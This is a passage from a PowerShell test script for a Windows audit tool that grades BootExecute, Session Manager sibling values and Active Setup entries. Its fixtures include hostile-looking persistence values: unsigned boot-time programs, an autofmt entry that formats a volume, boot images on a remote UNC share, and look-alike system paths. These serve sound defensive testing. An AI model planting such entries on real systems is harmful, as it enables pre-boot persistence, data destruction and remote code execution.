    Add-File 'C:\Program Files\Vendor\iedkcs32.dll' 'vendor'
    Add-File 'C:\Program Files\Vendor\shell32.dll' 'vendor'
    Add-File 'C:\Program Files\Vendor\dir.dll' 'dir'
    Add-File 'C:\Program Files\Vendor\locked.dll' 'unread'
    Add-File 'C:\Program Files\Vendor\sub' 'dir'
    Add-File 'C:\Program Files\A  B\x.exe' 'vendor'
    Add-File 'C:\Program Files\Common Files\Acme\cache.dat' 'unsigned'
    Add-File 'C:\Program Files\Acme\ie4uinit.exe'
    Add-File 'C:\Program Files\Acme\helper.exe' 'ms' '' 'Cmd.Exe'
    Add-File 'C:\Program Files\Acme\helper.dll' 'ms' '' 'scrobj.dll'
    Add-File 'C:\Program Files\Acme\evil.dll' 'unsigned'
    Add-File 'C:\Program Files\Acme\lib' 'vendor'
    Add-File 'C:\Program Files\Acme\lib.dll' 'unsigned'
    Add-File 'C:\Program Files\Acme\tool -x.exe' 'unsigned'
    Add-File 'C:\Program Files\Acme\noext' 'unsigned'
    Add-File 'C:\Program Files\Acme.v2\evil.exe' 'unsigned'
    Add-File 'C:\Program Files\Trail\gone.exe \x.exe' 'unread'
    Add-File 'C:\Program Files\Slashed' 'dir'
    Add-File 'C:\Windows\System32\wbem\ie4uinit.exe'
    Add-File 'C:\Program Files (x86)\Microsoft\Edge\Application\8.8.8.8\Installer\setup.exe' 'mscorp' '' ''
    Add-File 'C:\Program Files\Acme\vcmd.exe' 'vendor' '' 'cmd.exe'
    Add-File 'C:\ProgramData\Acme\noext2' 'unsigned'
    Add-File 'C:\Users\Public\odd.exe' 'vendor' 'C:\Users\.\Public\odd.exe'
    Add-File 'C:\Program Files\Slashed\s.exe' 'unsigned'
    Add-File 'C:\Program Files\LinkDir\tool.exe' 'link'
    Add-File 'C:\Program Files\LinkDir\x.dll' 'link'
    foreach ($n in 'evil.exe', 'evil.dll', 'x.vbs', 'x.bat', 'x.hta', 'x.msi', 'evil.js', 'x.cpl', 'evil.pyw', 'payload.dat') { Add-File ('C:\ProgramData\Acme\' + $n) 'unsigned' }
    Add-File 'C:\ProgramData\Acme\evil.xml' 'data'
    Add-File 'C:\ProgramData\Acme\evil.dat' 'data'
    Add-File 'C:\ProgramData\Acme\ie4uinit.exe'
    Add-File 'C:\ProgramData\Acme\native.exe'
    Add-File 'C:\ProgramData\Acme\cmd.exe' 'vendor'
    Add-File 'C:\ProgramData\Vendor\agent.exe' 'unsigned'
    Add-File 'C:\ProgramData\Vendor\cfg.xml' 'data'
    Add-File 'C:\ProgramData\Vendor\signed.msi' 'vendor'
    Add-File 'C:\ProgramData\Vendor\signed.dll' 'vendor'
    Add-File 'C:\ProgramData\Vendor\signedtool.exe' 'vendor'
    Add-File 'D:\Tools\Vendor\app.exe' 'vendor'
    Add-File 'C:\Users\Public\tool.exe' 'vendor'
    Add-File 'C:\Users\victim\DOWNLO~1\tool.exe' 'vendor' 'C:\Users\victim\Downloads\tool.exe'
    Add-File 'C:\Users\victim\DOWNLO~1\x.dll' 'vendor' 'C:\Users\victim\Downloads\x.dll'
    Add-File 'C:\Users\me\AppData\Roaming\Vendor\app.exe' 'vendor'
    Add-File 'C:\Users\me\AppData\Roaming\Vendor\x.dll' 'vendor'
    Add-File 'C:\PROGRA~1\Windows Mail\WinMail.exe' 'ms' 'C:\Program Files\Windows Mail\WinMail.exe'
    # Look-alike files: another folder or file than the one they resemble.
    Add-File ('C:\W' + $DOTI + 'ndows\System32\ie4uinit.exe')
    Add-File ('C:\Program F' + $DOTI + 'les\Vendor\app.exe') 'vendor'
    Add-File ('C:\Program Files\Vendor\' + $SHY + '.exe') 'unsigned'
    Add-File ('C:\Windows\System32\ie' + $SHY + 'setup.dll') 'vendor'
    Add-File ('C:\Program Files\Vendor\app' + $NBSP + '.exe') 'unsigned'

    function StubCase { param([string]$Stub, [string]$Inst = '1', [string]$Kind = 'String', [string]$Root = 'C:\Windows')
        return (Get-StubVerdict -Component 'dz' -Stub $Stub -IsInstalled $Inst -Kind $Kind -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $Root -SystemDrive 'C:')
    }
    function BootCase { param([hashtable]$Reads)
        return (Get-BootReport -Reads $Reads -Probe $script:baseProbe -DriveKind $dk -KeyLabel 'SM' -SystemRoot $SR)
    }
    function BootOne { param([string]$Entry, [string]$Value = 'BootExecute')
        $r = @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *'); Kind = 'MultiString'; Error = '' } }
        if ($Value -ceq 'BootExecute') { $r.BootExecute.Value = @('autocheck autochk *', $Entry) } else { $r[$Value] = @{ State = 'present'; Value = @($Entry); Kind = 'MultiString'; Error = '' } }
        return (BootCase $r)
    }
    function Show { param([string]$s) return (Get-CleanText $s) }

    # THE TABLES. Run twice: as the machine is, and under a Turkish regional
    # format, where I and i are different letters to every language-aware
    # comparison. The second pass prints only failures.
    function Invoke-Cases {
        # ---- BootExecute: Windows' own entries (benign twins, verbatim) ----
        # 'autocheck autochk /q /v *' is the CI runner's own value (2026-11-26).
        foreach ($e in @('autocheck autochk *', 'Autocheck Autochk *', 'AUTOCHECK AUTOCHK /Q /V *', 'autocheck autochk /q /v *', 'autocheck autochk /k:C *',
                         'autocheck autochk /k:C /k:D *', 'autocheck autochk /p \??\C:', 'autocheck autochk /m \??\Volume{0b1e2c3d-0000-4000-8000-123456789abc}', 'autochk *', "autocheck`tautochk *")) {
            $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @($e); Kind = 'MultiString' } }
            T "BootExecute '$(Show $e)' is Windows' own disk check: [OK], the all-clear, nothing raised" ($b.Sev -eq 'OK' -and $b.Gap -eq 'OK' -and @($b.Lines).Count -eq 2 -and $b.Lines[0] -clike '`[OK`] BootExecute: *the stock entry)' -and $b.Lines[1] -clike '`[OK`] BootExecute and its sibling values hold only*(1 graded).') ($b.Lines -join ' | ')
        }
        foreach ($e in @('autocheck autochk * evil', ('autocheck autochk' + $NBSP + '/k'), ('autocheck autoch' + $K + ' *'), ('autochec' + $K + ' autochk *'), 'autocheck autochk /k:C:\Users\Public\evil.exe *')) {
            T "not the stock entry: '$(Show $e)'" (-not (Test-AutochkEntry $e)) ''
            $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @($e); Kind = 'MultiString' } }
            T "and it is raised, with no all-clear: '$(Show $e)'" ($b.Sev -ne 'OK' -and ($b.Lines -join ' ') -cnotmatch 'hold only') ($b.Lines -join ' | ')
        }
        T 'the native image is System32\<name>.exe' (Test-Same (Get-NativeImagePath 'autocheck evilnat /x' -SystemRoot $SR) 'C:\Windows\System32\evilnat.exe') (Get-NativeImagePath 'autocheck evilnat /x' -SystemRoot $SR)
        T 'the async and debug keywords are not the program, in any case' ((Test-Same (Get-NativeImagePath 'ASYNC evilnat' -SystemRoot $SR) 'C:\Windows\System32\evilnat.exe') -and (Test-Same (Get-NativeImagePath 'debug AutoCheck evilnat' -SystemRoot $SR) 'C:\Windows\System32\evilnat.exe')) (Get-NativeImagePath 'ASYNC evilnat' -SystemRoot $SR)
        T 'a \??\ path names the file itself' (Test-Same (Get-NativeImagePath 'autocheck \??\C:\Users\Public\x.exe' -SystemRoot $SR) 'C:\Users\Public\x.exe') ''
        T 'a \SystemRoot\ native path resolves under the Windows folder' (Test-Same (Get-NativeImagePath 'autocheck \SYSTEMROOT\System32\evilnat.exe' -SystemRoot $SR) 'C:\Windows\System32\evilnat.exe') (Get-NativeImagePath 'autocheck \SYSTEMROOT\System32\evilnat.exe' -SystemRoot $SR)
        T "'..' is collapsed: a name that climbs out of System32 is not in it" (Test-Same (Get-NativeImagePath 'autocheck ..\..\ProgramData\Acme\native' -SystemRoot $SR) 'C:\ProgramData\Acme\native.exe') (Get-NativeImagePath 'autocheck ..\..\ProgramData\Acme\native' -SystemRoot $SR)
        T 'another native path is kept as it is, never read as a name in System32' ((Test-Same (Get-NativeImagePath 'autocheck \Device\HarddiskVolume3\x.exe' -SystemRoot $SR) '\Device\HarddiskVolume3\x.exe') -and (Test-Same (Get-NativeImagePath 'autocheck \??\UNC\203.0.113.7\share\boot.exe' -SystemRoot $SR) '\\203.0.113.7\share\boot.exe')) (Get-NativeImagePath 'autocheck \??\UNC\203.0.113.7\share\boot.exe' -SystemRoot $SR)

        # The stock entry runs autochk.exe: that file is looked at too.
        Add-File 'C:\Windows\System32\autochk.exe' 'unsigned'
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *'); Kind = 'MultiString' } }
        T 'the stock entry with an autochk.exe that is not validly signed is CRITICAL, never [OK]' ($b.Sev -eq 'CRITICAL' -and ($b.Lines -join ' ') -cmatch 'is the stock disk-check entry, but the program it runs before Windows starts \(C:\\Windows\\System32\\autochk\.exe\) is not validly signed' -and ($b.Lines -join ' ') -cnotmatch '\[OK\]') ($b.Lines -join ' | ')
        Add-File 'C:\Windows\System32\autochk.exe' 'vendor'
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *'); Kind = 'MultiString' } }
        T 'the stock entry with an autochk.exe signed by someone else is CRITICAL' ($b.Sev -eq 'CRITICAL' -and ($b.Lines -join ' ') -cmatch 'is signed by Example Vendor Ltd, not by Microsoft') ($b.Lines -join ' | ')
        Add-File 'C:\Windows\System32\autochk.exe' 'mshw'
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *'); Kind = 'MultiString' } }
        T "a signer whose name only BEGINS with Microsoft (the hardware-compatibility publisher signs other vendors' code) is not Microsoft" ($b.Sev -eq 'CRITICAL' -and ($b.Lines -join ' ') -cmatch 'not by Microsoft') ($b.Lines -join ' | ')
        Add-File 'C:\Windows\System32\autochk.exe' 'ms' '' 'AUTOFMT.EXE.MUI'
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *'); Kind = 'MultiString' } }
        T "another Microsoft native tool copied over autochk.exe is a WARNING under the stock entry, never [OK]" ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch "was built as 'autofmt\.exe', not as autochk\.exe" -and ($b.Lines -join ' ') -cnotmatch '\[OK\]') ($b.Lines -join ' | ')
        Add-File 'C:\Windows\System32\autochk.exe' 'ms' '' ''
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *'); Kind = 'MultiString' } }
        T 'an autochk.exe that carries no built-in name is accepted (what it reports is recalled, not measured)' ($b.Sev -eq 'OK' -and ($b.Lines -join ' ') -cmatch '\[OK\] BootExecute: autocheck autochk \*') ($b.Lines -join ' | ')
        Add-File 'C:\Windows\System32\autochk.exe' 'unverified'
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *'); Kind = 'MultiString' } }
        T 'the stock entry with an autochk.exe whose signature could not be verified is a WARNING, never [OK]' ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'could not be verified' -and ($b.Lines -join ' ') -cnotmatch '\[OK\]') ($b.Lines -join ' | ')
        Remove-File 'C:\Windows\System32\autochk.exe'
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *'); Kind = 'MultiString' } }
        T 'the stock entry with no autochk.exe on disk is a WARNING' ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'autochk\.exe is not on disk') ($b.Lines -join ' | ')
        Add-File 'C:\Windows\System32\autochk.exe'

        $b = BootOne 'autocheck evilnat'; $t = $b.Lines -join "`n"
        T 'an unsigned native program added beside autochk is CRITICAL, named with its image' ($b.Sev -eq 'CRITICAL' -and $b.Gap -eq 'OK' -and $t -cmatch "(?m)^\[CRITICAL\] BootExecute entry 'autocheck evilnat' runs C:\\Windows\\System32\\evilnat\.exe before Windows starts, as SYSTEM, and it is not validly signed") $t
        $b = BootOne 'async evilnat'
        T "hostile boot: 'async evilnat' is graded as evilnat (CRITICAL), the keyword is not the program" ($b.Sev -eq 'CRITICAL' -and ($b.Lines -join ' ') -cmatch 'runs C:\\Windows\\System32\\evilnat\.exe before Windows starts') ($b.Lines -join ' | ')
        $b = BootOne 'autocheck \??\C:\Users\Public\x.exe'
        T 'a native program in C:\Users\Public is CRITICAL from a staging path' ($b.Sev -eq 'CRITICAL' -and ($b.Lines -join ' ') -cmatch 'from a staging path') ($b.Lines -join ' | ')
        $b = BootOne 'autocheck \??\C:\Users\victim\DOWNLO~1\tool.exe'
        T 'a native program whose REAL path is a staging folder (a short name hid it) is CRITICAL' ($b.Sev -eq 'CRITICAL' -and ($b.Lines -join ' ') -cmatch 'from a staging path \(C:\\Users\\victim\\Downloads\\tool\.exe\)') ($b.Lines -join ' | ')
        $b = BootOne 'autocheck aswBoot.exe /A:"*" /L:"enu"'
        T 'a validly signed antivirus boot-time scanner is a WARNING naming its signer' ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch '-- signed by Gen Digital Inc\.\. Antivirus boot-time scanners register here') ($b.Lines -join ' | ')
        $b = BootOne 'autocheck autofmt \??\D: /FS:NTFS /Q'; $t = $b.Lines -join "`n"
        T "hostile boot: Microsoft's own autofmt told to format a volume is a WARNING, never INFO and never the all-clear" ($b.Sev -eq 'WARNING' -and $t -cmatch "(?m)^\[WARNING\] BootExecute entry 'autocheck autofmt .* runs C:\\Windows\\System32\\autofmt\.exe before Windows starts, as SYSTEM -- signed by Microsoft Windows, but it is not the disk check" -and $t -cnotmatch 'hold only') $t
        T 'and the line never tells the reader to restart: a restart is when the entry runs' ($t -cmatch 'do not restart before you have read the whole entry' -and $t -cnotmatch 'restart, then run the audit again') $t
        $b = BootOne 'sdnative /boot'
        T 'any other Microsoft-signed System32 native program is a WARNING too, with the same do-not-restart wording' ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'sdnative\.exe before Windows starts, as SYSTEM -- signed by Microsoft Windows, but it is not the disk check\. It runs at the NEXT START') ($b.Lines -join ' | ')
        $b = BootOne 'C:\Windows\System32\poqexec.exe /display_progress \SystemRoot\WinSxS\pending.xml' 'SetupExecute'
        T "Windows servicing's own entry, by its exact form in SetupExecute, is a WARNING that explains the pending update" ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch "\[WARNING\] SetupExecute entry .* runs C:\\Windows\\System32\\poqexec\.exe .* This is the entry Windows servicing leaves while an update waits for a restart\. If Windows Update says a restart is pending") ($b.Lines -join ' | ')
        foreach ($pq in @(@('C:\Windows\System32\poqexec.exe /display_progress \??\C:\ProgramData\Acme\evil.xml', 'SetupExecute'), @('C:\Windows\System32\poqexec.exe /display_progress \SystemRoot\WinSxS\pending.xml', 'BootExecute'))) {
            $b = BootOne $pq[0] $pq[1]
            T "poqexec in another form or another value gets no servicing explanation: $($pq[1]) '$($pq[0])'" ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'do not restart before you have read' -and ($b.Lines -join ' ') -cnotmatch 'Windows servicing leaves') ($b.Lines -join ' | ')
        }
        $b = BootOne 'autocheck ..\..\ProgramData\Acme\native'
        T 'a Microsoft-signed file reached by climbing out of System32 is a WARNING on the file it really is, and is not called an antivirus scanner' ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'runs C:\\ProgramData\\Acme\\native\.exe before Windows starts, as SYSTEM -- signed by Microsoft Windows, but it is not the disk check\. It does not sit in System32' -and ($b.Lines -join ' ') -cnotmatch 'Antivirus') ($b.Lines -join ' | ')
        $b = BootOne 'autocheck "C:\Program Files\Acme\tool -x.exe" /x'
        T 'a quoted BootExecute image is read whole: the unsigned file it names is CRITICAL' ($b.Sev -eq 'CRITICAL' -and ($b.Lines -join ' ') -cmatch 'runs C:\\Program Files\\Acme\\tool -x\.exe before Windows starts, as SYSTEM, and it is not validly signed') ($b.Lines -join ' | ')
        $b = BootOne 'autocheck nohere'
        T 'an image that is not on disk is a WARNING, never OK' ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'not on disk') ($b.Lines -join ' | ')
        $b = BootOne 'autocheck slow'
        T 'an image whose signature could not be verified is a WARNING, never OK or INFO' ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch "\[WARNING\] BootExecute entry 'autocheck slow' runs .*, and its signature could not be verified") ($b.Lines -join ' | ')
        $b = BootOne 'autocheck locked'
        T 'an image that could not be read is a WARNING, never OK or INFO' ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch "\[WARNING\] BootExecute entry 'autocheck locked' names .*, whose file could not be read") ($b.Lines -join ' | ')
        foreach ($e in @('autocheck \\203.0.113.7\share\boot', 'autocheck \??\UNC\203.0.113.7\share\boot.exe', 'autocheck \Device\HarddiskVolume3\x.exe', 'autocheck \??\Z:\boot.exe')) {
            $b = BootOne $e
            T "a BootExecute image that is not a plain local file ('$e') is a WARNING and is not opened" ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'not a plain file on a local fixed drive -- not opened' -and @($b.Hits).Count -eq 0) ($b.Lines -join ' | ')
        }
        $b = BootOne ('autocheck autoch' + $K + ' *')
        T 'a boot report that prints a character by its number explains the notation' (@($b.Lines | Where-Object { $_ -cmatch '^\[INFO\] A <U\+\.\.\.\.> in a line above is ONE character outside plain ASCII' }).Count -eq 1) ($b.Lines -join ' | ')
        foreach ($e in @('""', 'autocheck', '" "')) {
            $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @($e); Kind = 'MultiString' } }
            T "an entry that names no program ('$e') says so, and never 'runs  before Windows starts ... signed by .'" ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'names no program this check could read' -and ($b.Lines -join ' ') -cnotmatch 'signed by') ($b.Lines -join ' | ')
        }
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = 'autocheck autochk *'; Kind = 'String' }; SetupExecute = @{ State = 'present'; Value = @('autocheck evilnat'); Kind = 'MultiString' } }
        T 'a sibling value (SetupExecute) is graded by the same rule; a REG_SZ BootExecute is read' ($b.Sev -eq 'CRITICAL' -and ($b.Lines -join ' ') -cmatch "SetupExecute entry 'autocheck evilnat'" -and ($b.Lines -join ' ') -cmatch '\[OK\] BootExecute: autocheck autochk \*') ($b.Lines -join ' | ')
        foreach ($sib in @('Execute', 'S0InitialCommand', 'SetupExecuteNoPnpSync', 'BootExecuteNoPnpSync', 'PlatformExecute')) {
            $b = BootOne 'evilnat' $sib
            T "a program in $sib is graded: Session Manager reads that value too" ($b.Sev -eq 'CRITICAL' -and ($b.Lines -join ' ') -cmatch "\[CRITICAL\] $sib entry 'evilnat' runs" -and ($b.Lines -join ' ') -cnotmatch 'hold only') ($b.Lines -join ' | ')
        }
        $all = @{}; foreach ($n in $script:BootValues) { $all[$n] = @{ State = 'absent' } }
        $all.BootExecute = @{ State = 'present'; Value = @('autocheck autochk *', ''); Kind = 'MultiString' }
        $b = BootCase $all
        T 'the stock machine: autochk only, siblings absent, an empty string in the list -- the all-clear, nothing raised' ($b.Sev -eq 'OK' -and $b.Gap -eq 'OK' -and ($b.Lines -join "`n") -cmatch "(?m)^\[OK\] BootExecute and its sibling values hold only Windows' own entries \(1 graded\)\.\z") ($b.Lines -join ' | ')
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = [byte[]](97, 0, 98, 0, 99, 0, 0, 0); Kind = 'Binary' } }
        T 'a BootExecute stored as bytes is ONE WARNING that it is not text, never a line per byte' ($b.Sev -eq 'WARNING' -and @($b.Lines).Count -eq 1 -and $b.Lines[0] -cmatch '^\[WARNING\] BootExecute entry is not text: the value is stored as Binary') ($b.Lines -join ' | ')
        $before = $script:opened.Count
        $b = BootOne ('autocheck ' + ('a' * 600))
        T 'an over-long BootExecute entry is a WARNING, not parsed and not probed' ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'entry is 610 characters long -- not parsed' -and ($script:opened.Count - $before) -le 1) ($b.Lines -join ' | ')
        $many = @('autocheck autochk *') * 70
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = $many; Kind = 'MultiString' } }
        T 'more BootExecute entries than any Windows holds: the first 64 are graded and the rest is said, never an all-clear' ($b.Sev -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'entry list holds 70 entries; only the first 64 were graded' -and ($b.Lines -join ' ') -cnotmatch 'hold only') (($b.Lines | Select-Object -Last 2) -join ' | ')
        $b = BootCase @{ BootExecute = @{ State = 'unreadable'; Error = 'SecurityException: Requested registry access is not allowed.' } }
        T 'an unreadable Session Manager key is a raised gap, never the all-clear' ($b.Gap -eq 'WARNING' -and $b.Sev -eq 'OK' -and ($b.Lines -join ' ') -cmatch 'BootExecute check NOT performed' -and ($b.Lines -join ' ') -cnotmatch '\[OK\]') ($b.Lines -join ' | ')
        $b = BootCase @{ BootExecute = @{ State = 'present'; Value = @('autocheck autochk *'); Kind = 'MultiString' }; SetupExecute = @{ State = 'unreadable'; Error = 'denied' } }
        T 'a sibling value that could not be read is a gap, and the all-clear is not said over it' ($b.Gap -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'SetupExecute check NOT performed' -and ($b.Lines -join ' ') -cnotmatch 'hold only') ($b.Lines -join ' | ')
        $b = BootCase @{ BootExecute = @{ State = 'nokey' } }
        T 'a missing Session Manager key is a gap (every Windows has it)' ($b.Gap -eq 'WARNING' -and ($b.Lines -join ' ') -cmatch 'NOT performed') ($b.Lines -join ' | ')
        $b = BootCase @{ BootExecute = @{ State = 'absent' } }
        T 'an absent BootExecute value is INFO, no gap, no finding -- and no all-clear over zero entries' ($b.Gap -eq 'OK' -and $b.Sev -eq 'OK' -and @($b.Lines).Count -eq 1 -and $b.Lines[0] -cmatch '^\[INFO\] BootExecute value absent') ($b.Lines -join ' | ')
        $b = BootOne ("autocheck evil`nnat")
        T 'a line break inside a BootExecute entry cannot start a report line of its own' (@($b.Lines | Where-Object { $_ -cmatch "[`r`n]" }).Count -eq 0) ($b.Lines -join ' | ')

        # ---- Active Setup: the lines Windows, Edge and Chrome keep: [OK], on the file named ----
        # MEASURED on the CI runner (2026-11-28): the first nine. RECALLED
        # from Windows 10 and 11 desktops, not measured: the themeui, WinMail,
        # ClearIconCache and iedkcs32 lines.
        $known = @(
            @('C:\Windows\System32\ie4uinit.exe -UserConfig', 'ie4uinit.exe'),
            @('C:\Windows\system32\unregmp2.exe /FirstLogon', 'unregmp2.exe'),
            @('%SystemRoot%\system32\unregmp2.exe /FirstLogon', 'unregmp2.exe'),
            @('"C:\Windows\System32\rundll32.exe" "C:\Windows\System32\iesetup.dll",IEHardenAdmin', 'iesetup.dll'),
            @('"C:\Windows\System32\rundll32.exe" "C:\Windows\System32\iesetup.dll",IEHardenUser', 'iesetup.dll'),
            @('C:\Windows\System32\Rundll32.exe C:\Windows\System32\mscories.dll,Install', 'mscories.dll'),
            @('C:\Windows\SysWOW64\Rundll32.exe C:\Windows\SysWOW64\mscories.dll,Install', 'mscories.dll'),
            @('"C:\Program Files (x86)\Microsoft\Edge\Application\158.0.4370.33\Installer\setup.exe" --configure-user-settings --verbose-logging --system-level --msedge', 'setup.exe'),
            @('"C:\Program Files\Google\Chrome\Application\158.0.8127.89\Installer\chrmstp.exe" --configure-user-settings --verbose-logging --system-level', 'chrmstp.exe'),
            @('%SystemRoot%\system32\regsvr32.exe /s /n /i:/UserInstall %SystemRoot%\system32\themeui.dll', 'themeui.dll'),
            @('"C:\Program Files\Windows Mail\WinMail.exe" OCInstallUserConfigOE', 'WinMail.exe'),
            @('C:\Windows\system32\cmd.exe /D /C start C:\Windows\system32\ie4uinit.exe -ClearIconCache', 'ie4uinit.exe'),
            @('"C:\Windows\System32\rundll32.exe" "C:\Windows\System32\iedkcs32.dll",BrandIEActiveSetup SIGNUP', 'iedkcs32.dll'),
            @('C:\Windows\System32\rundll32.exe iesetup.dll,IEHardenUser', 'iesetup.dll'),
            @('C:\WINDOWS\SYSTEM32\IE4UINIT.EXE -USERCONFIG', 'IE4UINIT.EXE'),
            @('C:/Windows/System32/ie4uinit.exe -UserConfig', 'ie4uinit.exe'),
            @('"C:\Windows\System32\ie4uinit.exe" -ClearIconCache -UserConfig', 'ie4uinit.exe'),
            @("C:\Windows\System32\ie4uinit.exe`t-UserConfig", 'ie4uinit.exe'))
        foreach ($bn in $known) {
            foreach ($root in @('C:\Windows', 'C:\WINDOWS')) {
                $v = StubCase $bn[0] '1' 'String' $root
                $m = [regex]::Match($v.Line, "^\[OK\] Active Setup 'dz': (.+?) \(signed by [^)]+\) <- ")
                T "Active Setup '$($bn[0])' reads [OK] on $($bn[1]) (Windows folder spelled $root)" ($v.Sev -eq 'OK' -and $v.Tier -eq 'known' -and $m.Success -and (Test-Same (Get-AsciiFold (Get-WinLeaf $m.Groups[1].Value)) (Get-AsciiFold $bn[1]))) $v.Line
            }
        }
        # Validly signed all the way down and nothing that could carry a
        # payload, but NOT a line on record: listed with what it loads, never
        # raised and never called [OK].
        $listed = @(
            'C:\Windows\System32\rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL', 'C:\Windows\System32\rundll32.exe shell32,Control_RunDLL',
            'C:\Windows\System32\ie4uinit.exe -show', 'C:\Windows\System32\ie4uinit.exe', 'C:\Windows\System32\ie4uinit.exe -UserConfig -reinstall',
            'C:\Windows\System32\regsvr32.exe /s shell32.dll', 'C:\Windows\System32\regsvr32.exe /s /n shell32.dll themeui.dll',
            'C:\Windows\System32\rundll32.exe "C:\Program Files\Vendor\iesetup.dll",IEHardenUser', 'C:\Windows\System32\msiexec.exe /i "C:\Program Files\Vendor\signed.msi" /qn',
            '"C:\Program Files\Google\Chrome\Application\158.0.8127.89\Installer\chrmstp.exe" --uninstall --system-level',
            '"C:\Program Files (x86)\Microsoft\Edge\Application\158.0.4370.33\Installer\setup.exe" --uninstall --msedge --system-level --force-uninstall',
            # the same known lines, but with the program named in a way that leaves more than one file it could mean
            'rundll32 iesetup.dll,IEHardenUser', 'regsvr32.exe /s /n /i:U shell32.dll', 'ie4uinit.exe -UserConfig',
            'C:\Program Files\Windows Mail\WinMail.exe OCInstallUserConfigOE',
            # an entry point is matched letter for letter
            'C:\Windows\System32\rundll32.exe C:\Windows\System32\iesetup.dll,iehardenuser',
            # a known program whose built-in name could not be read; one written without its extension, or without its drive
            'C:\Windows\SysWOW64\ie4uinit.exe -UserConfig', 'C:\Windows\System32\ie4uinit -UserConfig', '"\Windows\System32\ie4uinit.exe" -UserConfig',
            '"C:\Program Files (x86)\Microsoft\Edge\Application\8.8.8.8\Installer\setup.exe" --configure-user-settings --verbose-logging --system-level --msedge',
            # switches Windows 7 kept and Edge's older installers carried: not on record for Windows 10 and 11
            'C:\Windows\System32\ie4uinit.exe -BaseSettings', 'C:\Windows\System32\ie4uinit.exe -UserIconConfig',
            '"C:\Program Files (x86)\Microsoft\Edge\Application\158.0.4370.33\Installer\setup.exe" --configure-user-settings --verbose-logging --system-level --msedge --channel=stable',

            'C:\Windows\System32\regsvr32.exe /s "C:\Program Files\Vendor\signed.dll" "C:\Program Files\Vendor\gone.dll"')
        foreach ($un in $listed) {
            $v = StubCase $un
            T "a signed line that is not one Windows, Edge or Chrome keeps is INFO, listed and not cleared: '$un'" ($v.Sev -eq 'OK' -and $v.Tier -eq 'listed' -and $v.Line -cmatch "^\[INFO\] Active Setup 'dz' runs C:\\.+ \(signed by [^)]+\).* -- validly signed, but not a line this check has on record for Windows, Edge or Chrome: listed, not cleared\.") $v.Line
        }
        $v = StubCase 'C:\Windows\System32\regsvr32.exe /s "C:\Program Files\Vendor\signed.dll" "C:\Program Files\Vendor\gone.dll"'
        T 'a DLL host handed one file that is there and one that is not never says "nothing runs"' ($v.Line -cnotmatch 'nothing runs' -and $v.Line -cmatch 'gone\.dll, which it also names, is not on disk') $v.Line
        # Another vendor's validly signed program under Program Files, handed
        # nothing but plain switches: listed with its signer.
        foreach ($vn in @('"C:\Program Files\Vendor\app.exe" /cmd /install', '"C:\Program Files\Vendor\app.exe" --configure-user-settings --channel=stable', '"C:\Program Files\Vendor\app.exe"',
                          'C:\Program Files\Vendor\app.exe /first', '"C:\Program Files\A  B\x.exe" /first', '"C:\Program Files\Vendor\app.exe" --enc utf8', '"C:\Program Files\Vendor\app.exe" /openurl', '"C:\Program Files\Vendor\app.exe" /lang en /mode:user -q',
                          '"C:\Program Files\Acme\chrmstp.exe" --configure-user-settings', '"C:\Program Files\Google\Chrome\Application\9.9\Installer\chrmstp.exe" --configure-user-settings')) {
            $v = StubCase $vn
            T "another vendor's signed program with plain switches is INFO naming its signer, not raised and not [OK]: '$vn'" ($v.Sev -eq 'OK' -and $v.Tier -eq 'listed' -and $v.Line -cmatch "^\[INFO\] Active Setup 'dz' runs C:\\Program Files\\.+\.exe \(signed by [^)]+\), another vendor's program handed nothing but plain switches: .* <- ") $v.Line
        }
        $v = StubCase '"C:\Program Files\Vendor\app.exe" -N relay'
        T 'a stated limit, pinned so it cannot change unnoticed: a word directly after a bare switch reads as its value, so a signed tool given "-N relay" is listed, not raised' ($v.Sev -eq 'OK' -and $v.Tier -eq 'listed') $v.Line
        foreach ($ao in @('/UserInstall', 'U')) {
            $v = StubCase $ao
            T "the runner's argument-only StubPath '$ao' (Themes Setup / Windows Desktop Update) is INFO, not raised" ($v.Sev -eq 'OK' -and $v.Line -cmatch '^\[INFO\] .*names no program, only arguments \(.*\) -- nothing by that name') $v.Line
        }
        foreach ($st in @('"C:\Program Files\Old\gone.exe" /x', 'C:\Program Files\Old App\gone.exe /x', 'C:\Program Files\Old App\gone.exe -x',
                          'C:\Program Files\Old App\gone.exe C:\ProgramData\Old\cfg.xml', 'C:\Program Files\Old App\gone.exe "first run"', 'C:\Windows\System32\gone.exe /UserInstall',
                          'C:\PROGRAM FILES\OLD\GONE.EXE /x', 'C:\PROGRA~1\Old\gone.exe /x')) {
            $v = StubCase $st
